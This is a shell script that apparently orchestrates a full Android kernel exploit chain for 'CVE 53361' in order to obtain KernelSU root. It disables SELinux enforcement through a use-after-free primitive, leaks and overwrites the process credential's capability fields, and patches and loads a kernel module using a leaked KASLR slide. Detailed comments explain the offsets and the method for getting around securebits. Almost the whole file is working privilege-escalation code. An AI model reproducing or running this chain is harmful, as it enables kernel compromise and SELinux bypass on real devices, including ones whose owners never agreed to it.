#!/system/bin/sh
# Full 53361 -> KernelSU chain for the branch test.
# Prerequisites staged in /data/local/tmp:
#   cve53361 engine, hb-manager.ko (source), ko_patch,
#   syms_kernel.txt, cve53361-post.sh.
# The post child prints the KSU outcome; this wrapper waits for its done
# file before printing HB_CHAIN_DONE, so the app's task status cannot update
# before the real chain has finished.
BIN=${HB53361_ENGINE:-/data/local/tmp/cve53361}
PROFILE=${CVE53361_PROFILE:-/data/local/tmp/cve53361.profile}
if [ -f "$PROFILE" ]; then
  run_engine() { "$BIN" --profile "$PROFILE" "$@"; }
else
  run_engine() { "$BIN" "$@"; }
fi
# One UAF hit carries both cap_permitted and cap_bset: cred_caps_off (0x44)
# + cred_fsuid_off (0x34) are passed as a pair, and __skb_unlink's reciprocal
# store sets cap_permitted.  The old 0x28 securebits field is gone: the shell
# securebits are 0x2f and locked, so the cred child makes its mount
# namespace private, remounts /data without MS_NOSUID (in that namespace
# only), and tags the engine and a /system/bin/sh copy with
# security.capability.  File caps survive exec regardless of securebits;
# the F write is gone entirely.
CRED_PERM_OFF=$(sed -n 's/^cred_fsuid_off=//p' "$PROFILE" 2>/dev/null)
CRED_BSET_OFF=$(sed -n 's/^cred_caps_off=//p' "$PROFILE" 2>/dev/null)
[ -n "$CRED_PERM_OFF" ] || CRED_PERM_OFF=0x34
[ -n "$CRED_BSET_OFF" ] || CRED_BSET_OFF=0x44
SH_CAP=/data/local/tmp/hb-sh-cap
PROG=/data/local/tmp/uaf_progress
DONE=/data/local/tmp/cve53361.done
REBOOT_MARK=/data/local/tmp/cve53361-reboot-required
WINDOW_OPEN=0
CRED_READY=0
POST_RELEASED=0
FORCED_REBOOT=0
RESTORE_DONE=0
RESTORE_RC=1
TOKEN=${TOKEN:-}

mark_reboot() {
  BB=$(cat /proc/sys/kernel/random/boot_id 2>/dev/null)
  {
    echo "boot_id=$BB"
    echo "reason=$1"
  } > "$REBOOT_MARK.tmp" 2>/dev/null && mv -f "$REBOOT_MARK.tmp" "$REBOOT_MARK" 2>/dev/null
  sync 2>/dev/null
  echo "HB53361_REBOOT_REQUIRED=1 reason=$1"
}

clear_reboot_if_safe() {
  [ "$FORCED_REBOOT" = 0 ] || return 0
  BB=$(cat /proc/sys/kernel/random/boot_id 2>/dev/null)
  MB=$(sed -n 's/^boot_id=//p' "$REBOOT_MARK" 2>/dev/null)
  [ -n "$MB" ] && [ "$MB" = "$BB" ] && rm -f "$REBOOT_MARK" 2>/dev/null
  return 0
}

restore_native() {
  [ "$RESTORE_DONE" = 0 ] || return "$RESTORE_RC"
  RESTORE_DONE=1
  # Once the cred child has the two capability writes, handing it off is the
  # strongest recovery path: cve53361-post.sh restores enforcing on every exit.
  if [ "$CRED_READY" = 1 ] && [ "$POST_RELEASED" = 0 ] && [ -n "$TOKEN" ]; then
    echo 1 > "/data/local/tmp/credchild_go_$TOKEN" 2>/dev/null
    POST_RELEASED=1
  fi
  if [ "$POST_RELEASED" = 1 ]; then
    i=0
    while [ "$i" -lt 150 ] && [ ! -f "$DONE" ]; do
      sleep 0.1 2>/dev/null || sleep 1
      i=$((i+1))
    done
    [ -f "$DONE" ] && cat "$DONE"
  fi
  ENF=$(cat /sys/fs/selinux/enforce 2>/dev/null)
  if [ "$ENF" != "1" ]; then
    printf '1' > /sys/fs/selinux/enforce 2>/dev/null
    setenforce 1 >/dev/null 2>&1
    ENF=$(cat /sys/fs/selinux/enforce 2>/dev/null)
  fi
  if [ "$ENF" != "1" ]; then
    for SU in /data/adb/ksu/bin/su /system/bin/su; do
      [ -x "$SU" ] || continue
      /system/bin/timeout 15 "$SU" -c 'setenforce 1' >/dev/null 2>&1
      ENF=$(cat /sys/fs/selinux/enforce 2>/dev/null)
      [ "$ENF" = "1" ] && break
    done
  fi
  echo "HB53361_ENFORCE=$ENF"
  if [ "$ENF" = "1" ]; then
    RESTORE_RC=0
    echo "HB53361_RESTORE_OK=1"
    clear_reboot_if_safe
  else
    RESTORE_RC=1
    echo "HB53361_RESTORE_OK=0"
    mark_reboot native_enforce_unrestored
  fi
  if [ "$FORCED_REBOOT" = 1 ]; then
    RESTORE_RC=1
    mark_reboot native_interrupted
  fi
  return "$RESTORE_RC"
}

finish() {
  exit "${1:-1}"
}

on_exit() {
  RC=$?
  trap - EXIT HUP INT TERM
  restore_native
  REST=$?
  [ "$REST" -eq 0 ] || RC=1
  rm -f "$SH_CAP"
  echo "HB53361_RESTORE_RC=$REST"
  if [ "${HB53361_SUPPRESS_DONE:-0}" = "1" ]; then
    echo "HB53361_CHAIN_RC=$RC"
  else
    echo "HB_CHAIN_DONE=1 HB_RC=$RC"
  fi
  exit "$RC"
}
trap 'on_exit' EXIT
trap 'FORCED_REBOOT=1; exit 129' HUP
trap 'FORCED_REBOOT=1; exit 130' INT
trap 'FORCED_REBOOT=1; exit 143' TERM

# ProcessStreamingRunner can destroy the outer shell on timeout/cancellation.
# The App then re-enters this same recovery path in a fresh shell.  A timeout
# remains reboot-required even if enforcing can be read back as 1, because the
# interrupted engine/post state is no longer fully proveable.
if [ "${HB53361_RECOVER_ONLY:-0}" = "1" ]; then
  FORCED_REBOOT=1
  WINDOW_OPEN=1
  exit 1
fi

BB=$(cat /proc/sys/kernel/random/boot_id 2>/dev/null)
if [ -f "$REBOOT_MARK" ]; then
  MB=$(sed -n 's/^boot_id=//p' "$REBOOT_MARK" 2>/dev/null)
  if [ -z "$MB" ] || [ "$MB" = "$BB" ]; then
    FORCED_REBOOT=1
    echo "HB53361_REBOOT_BLOCKED=1"
    echo "HB53361_REBOOT_REQUIRED=1"
    exit 1
  fi
  rm -f "$REBOOT_MARK" 2>/dev/null
fi
rm -f "$DONE" /data/local/tmp/credinfo /data/local/tmp/credchild_* \
      /data/local/tmp/execprobe_* /data/local/tmp/cve53361mod.ko
: > "$PROG"
# FIX-20261130 (gfde safegate no-op runs): engine output capture + prechecks.
HBLOGDIR=/data/local/tmp/cve53361-logs
rm -rf "$HBLOGDIR" 2>/dev/null
mkdir -p "$HBLOGDIR" 2>/dev/null
run_logged() {
  _tag="$1"; shift
  run_engine "$@" > "$HBLOGDIR/${_tag}.log" 2>&1
  _rc=$?
  echo "HB53361_RUN tag=${_tag} rc=${_rc} bytes=$(wc -c < "$HBLOGDIR/${_tag}.log" 2>/dev/null)"
  tail -5 "$HBLOGDIR/${_tag}.log" 2>/dev/null
  return $_rc
}
echo "$BIN" > /data/local/tmp/cve53361_engine
if [ -f "$PROFILE" ]; then
  echo "HB53361_PROFILE=file token=$(sed -n 's/^token=//p' "$PROFILE" 2>/dev/null) selinux=$(sed -n 's/^selinux_link=//p' "$PROFILE" 2>/dev/null)"
else
  echo "HB53361_PROFILE=missing path=$PROFILE (engine falls back to link-time g142 facts)"
fi
[ -x "$BIN" ] || { echo "HB53361_ENGINE=not_executable path=$BIN"; finish 1; }
if [ ! -e /dev/uhid ]; then
  echo "HB53361_ANCHOR=missing dev=/dev/uhid (53361 cannot leak slide on this device; try 98260 route)"
  finish 1
fi
ls /dev/input/event* >/dev/null 2>&1 || echo "HB53361_ANCHOR_WARN=no_evdev_node"
{
  echo "SELINUX_HIDE=${HB53361_SELINUX_HIDE:-0}"
  echo "ALLOW_SHELL=${HB53361_ALLOW_SHELL:-1}"
  # Same feature switches MagicRoot exposes; the post applies them through
  # `ksud feature set` while the permissive window is still open.
  echo "SU_COMPAT=${HB53361_SU_COMPAT:-1}"
  echo "KERNEL_UMOUNT=${HB53361_KERNEL_UMOUNT:-1}"
  echo "ADB_ROOT=${HB53361_ADB_ROOT:-0}"
  # The App pins the manager ksud in $WORK/ksu/ksud and exports its path;
  # fall back to the historical staged copy only for a manual run.
  echo "KSUD_SRC=${CVE53361_KSUD:-/data/local/tmp/ksud-cleanroom}"
  echo "MANAGER_PKG=${CVE53361_MANAGER_PKG:-}"
} > /data/local/tmp/cve53361_options

echo "enforce_before=$(cat /sys/fs/selinux/enforce 2>/dev/null)"
export CVE53361_POST=/data/local/tmp/cve53361-post.sh

# 0) Open the permissive window with the 53361 engine's own selinux target.
#    This is the same CVE's dataref-decrement primitive (no other chain).
#    If the caller is already permissive (e.g. retrying after a failed post),
#    do not decrement selinux_state again.
ENF_PRE=$(cat /sys/fs/selinux/enforce 2>/dev/null)
if [ "$ENF_PRE" = "0" ]; then
  echo "HB53361_ENFORCE_PRE=0 already_permissive"
else
  i=0
  while [ "$i" -lt 3 ]; do
    i=$((i+1))
    echo "=== SELINUX RUN $i ==="
    run_logged "selinux-$i" chain2 --attempts 300 --gate 0 --safegate 1 --target selinux
    [ "$(cat /sys/fs/selinux/enforce 2>/dev/null)" = "0" ] && break
  done
  ENF_PRE=$(cat /sys/fs/selinux/enforce 2>/dev/null)
  echo "HB53361_ENFORCE_PRE=$ENF_PRE"
fi
if [ "$ENF_PRE" != "0" ]; then
  echo "HB53361_SELINUX=not_permissive"
  finish 1
fi
WINDOW_OPEN=1

run_logged "credleak" chain2 --attempts 1 --gate 0 --wtarg credleak
TOKEN=$(cut -d' ' -f1 /data/local/tmp/credinfo 2>/dev/null)
CPID=$(cut -d' ' -f2 /data/local/tmp/credinfo 2>/dev/null)
echo "token=$TOKEN cpid=$CPID"
if [ -z "$TOKEN" ] || [ -z "$CPID" ]; then
  echo "CVE53361_CRED=missing"
  finish 1
fi

fired() { grep -c "safe_fired" "$PROG" 2>/dev/null; }
ALL_OK=1
# One hit instead of two.  __skb_unlink writes both *(T)=F and *(F)=T-8;
# T=cred+cred_caps_off and F=cred+cred_fsuid_off make the second store land
# its high 32 bits (the cred address's 0xffffffXX prefix, which carries
# SETUID/SYS_MODULE/SYS_ADMIN) on cap_permitted.cap[0] (cred+0x38), while the
# first store lands the same prefix on cap_bset.cap[0] (cred+0x48).  The low
# halves land in the unused cap[1] words.  The engine derives F from the
# leaked cred address, so this run needs no --faddr and never touches a
# 4G-aligned scratch page.  A miss aborts instead of loading a module
# without the capability.
for spec in "$CRED_BSET_OFF,$CRED_PERM_OFF"; do
  BEFORE=$(fired)
  hit=0
  n=0
  while [ "$n" -lt 8 ]; do
    n=$((n+1))
    run_logged "coremode-$spec-run$n" chain2 --attempts 200 --gate 0 --safegate 1 --skbhost 1 \
      --wtarg "credinfo:$spec" --target coremode
    AFTER=$(fired)
    if [ "$AFTER" -gt "$BEFORE" ]; then
      echo "=== FIELD $spec HIT run=$n (fired $BEFORE -> $AFTER) ==="
      hit=1
      break
    fi
    echo "=== FIELD $spec miss run=$n ==="
  done
  if [ "$hit" -ne 1 ]; then
    echo "=== FIELD $spec FAILED after $n runs ==="
    ALL_OK=0
    break
  fi
done
if [ "$ALL_OK" -ne 1 ]; then
  echo "HB53361_FIELDS=fail"
  finish 1
fi
CRED_READY=1

SLIDE=$(cat /data/local/tmp/cve53361_slide 2>/dev/null)
echo "slide=${SLIDE:-missing}"
if [ -z "$SLIDE" ] || [ ! -x /data/local/tmp/ko_patch ] || [ ! -f /data/local/tmp/hb-manager.ko ]; then
  echo "HB53361_KO_PATCH=missing_inputs slide=${SLIDE:-none}"
  finish 1
fi
KO_OUT=$(TRACK_THRONE_COND=1 /data/local/tmp/ko_patch /data/local/tmp/hb-manager.ko \
  /data/local/tmp/hb-manager-patched.ko /data/local/tmp/syms_kernel.txt \
  "$SLIDE" "$(uname -r)" 2>&1)
KO_RC=$?
echo "$KO_OUT" | tail -6
echo "HB53361_KO_PATCH_RC=$KO_RC"
if [ "$KO_RC" != "0" ]; then
  # Recovery may hand the cred child to post; never let it load a partial KO.
  rm -f /data/local/tmp/hb-manager-patched.ko
  finish 1
fi

echo 1 > "/data/local/tmp/credchild_go_$TOKEN"
POST_RELEASED=1
echo "=== GO WRITTEN for $TOKEN ==="
i=0
while [ "$i" -lt 3000 ]; do
  [ -f "$DONE" ] && break
  sleep 0.1 2>/dev/null || sleep 1
  i=$((i+1))
done
if [ -f "$DONE" ]; then
  cat "$DONE"
  RC=$(sed -n 's/.*HB53361_DONE=\([01]\).*/\1/p' "$DONE" | tail -1)
  [ "$RC" = 1 ] && HB_RC=0 || HB_RC=1
else
  echo "HB53361_DONE=0 reason=timeout"
  HB_RC=1
fi
finish "$HB_RC"
